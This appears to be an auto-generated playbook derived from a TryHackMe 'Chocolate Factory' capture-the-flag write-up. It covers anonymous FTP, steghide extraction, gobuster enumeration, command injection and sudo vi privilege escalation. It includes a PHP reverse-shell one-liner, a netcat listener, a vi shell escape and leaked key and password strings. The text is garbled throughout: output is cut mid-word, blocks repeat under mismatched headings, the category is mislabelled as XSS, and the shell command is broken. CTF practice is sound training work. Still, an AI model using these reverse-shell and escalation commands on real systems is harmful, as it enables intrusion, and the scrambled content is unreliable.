# Chocolate Factory

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C19EF3C15A060EAD`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Chocolate Factory.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Chocolate%20Factory.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

found port 21 ftp, port 22 ssh, port 80 http and more

## Concept

found port 21 ftp, port 22 ssh, port 80 http and more

## Objective

Reproduce the documented solution for Chocolate Factory and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- ftp
- steghide
- steghide (command 2)
- gobuster

## Tools

gobuster, dirb, netcat, python, strings, steghide, tcpdump, john

## Phases

### analysis: ftp

Connected to {target_ip}. 220 (vsFTPd 3.0.3) Name ({target_ip}:kali): anonymous 331 Please specify the password. Password: 230 Login successful. Remote system type is UNIX. Using binary mode to transfer files. ftp> ls 229 Entering Extended Passive Mode (|||21456|) 150 Here comes the directory listing. rw-rw-r-- 1 1000 1000 208838 Sep 30 2020 gum_room.jpg 226 Directory send OK. ftp> get gum_room.jpg local: gum_room.jpg remote: gum_room.jpg 229 Entering Extended Passive Mode (|||52109|) 150 Openin

Documented artifact:
ftp {target_ip}

### analysis: steghide

daemon:*:18380:0:99999:7::: bin:*:18380:0:99999:7::: sys:*:18380:0:99999:7::: sync:*:18380:0:99999:7::: games:*:18380:0:99999:7::: man:*:18380:0:99999:7::: lp:*:18380:0:99999:7::: mail:*:18380:0:99999:7::: news:*:18380:0:99999:7::: uucp:*:18380:0:99999:7::: proxy:*:18380:0:99999:7::: www-data:*:18380:0:99999:7::: backup:*:18380:0:99999:7::: list:*:18380:0:99999:7::: irc:*:18380:0:99999:7::: gnats:*:18380:0:99999:7::: nobody:*:18380:0:99999:7::: systemd-timesync:*:18380:0:99999:7::: systemd-netwo

```bash
steghide extract -sf gum_room.jpg
```

### analysis: steghide (command 2)

daemon:*:18380:0:99999:7::: bin:*:18380:0:99999:7::: sys:*:18380:0:99999:7::: sync:*:18380:0:99999:7::: games:*:18380:0:99999:7::: man:*:18380:0:99999:7::: lp:*:18380:0:99999:7::: mail:*:18380:0:99999:7::: news:*:18380:0:99999:7::: uucp:*:18380:0:99999:7::: proxy:*:18380:0:99999:7::: www-data:*:18380:0:99999:7::: backup:*:18380:0:99999:7::: list:*:18380:0:99999:7::: irc:*:18380:0:99999:7::: gnats:*:18380:0:99999:7::: nobody:*:18380:0:99999:7::: systemd-timesync:*:18380:0:99999:7::: systemd-netwo

```bash
cat b64.txt | base64 -d
```

### analysis: gobuster

/home.php (Status: 200) [Size: 569] we got command injection on this page kali machine laksdhfas congratulations you have found the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' Keep its safe copy id_rsa to kali machine

```bash
gobuster dir --url http://{target_ip} -w /usr/share/wordlists/dirb/common.txt -t 60 -k -x py,html,txt,php,tar,zip,old,bak
```

**Expected:** rlwrap nc -nlvp 4444
...
script -qc /bin/bash /dev/null
...
nano charlie_key

### analysis: gobuster (command 2)

/home.php (Status: 200) [Size: 569] we got command injection on this page kali machine laksdhfas congratulations you have found the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' Keep its safe copy id_rsa to kali machine

Documented artifact:
php -r '$sock=fsockopen("{target_ip}",4444);exec("/bin/sh -i &3 2>&3");'

**Expected:** rlwrap nc -nlvp 4444
...
script -qc /bin/bash /dev/null
...
nano charlie_key

### analysis: gobuster (command 3)

/home.php (Status: 200) [Size: 569] we got command injection on this page kali machine laksdhfas congratulations you have found the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' Keep its safe copy id_rsa to kali machine

```bash
strings key_rev_key
```

**Expected:** rlwrap nc -nlvp 4444
...
script -qc /bin/bash /dev/null
...
nano charlie_key

### analysis: priv esc

==(ALL : !root) NOPASSWD: /usr/bin/vi== enter key found print(mess)# python root.py Enter the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' _ _ _ _ _ Enter the key you found!*b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='* What is Charlie's password?*cn7824* change user to charlie *No answer needed* Enter the user flag*<REDACTED_FLAG>* Enter the root flag*<REDACTED_FLAG>*

Documented artifact:
sudo vi -c ':!/bin/sh' /dev/null

**Expected:** sudo -l

### analysis: priv esc (command 2)

==(ALL : !root) NOPASSWD: /usr/bin/vi== enter key found print(mess)# python root.py Enter the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' _ _ _ _ _ Enter the key you found!*b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='* What is Charlie's password?*cn7824* change user to charlie *No answer needed* Enter the user flag*<REDACTED_FLAG>* Enter the root flag*<REDACTED_FLAG>*

```bash
cd /root
```

**Expected:** sudo -l

### analysis: priv esc (command 3)

==(ALL : !root) NOPASSWD: /usr/bin/vi== enter key found print(mess)# python root.py Enter the key: b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=' _ _ _ _ _ Enter the key you found!*b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='* What is Charlie's password?*cn7824* change user to charlie *No answer needed* Enter the user flag*<REDACTED_FLAG>* Enter the root flag*<REDACTED_FLAG>*

```bash
python root.py
```

**Expected:** sudo -l

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Chocolate Factory.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Chocolate%20Factory.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
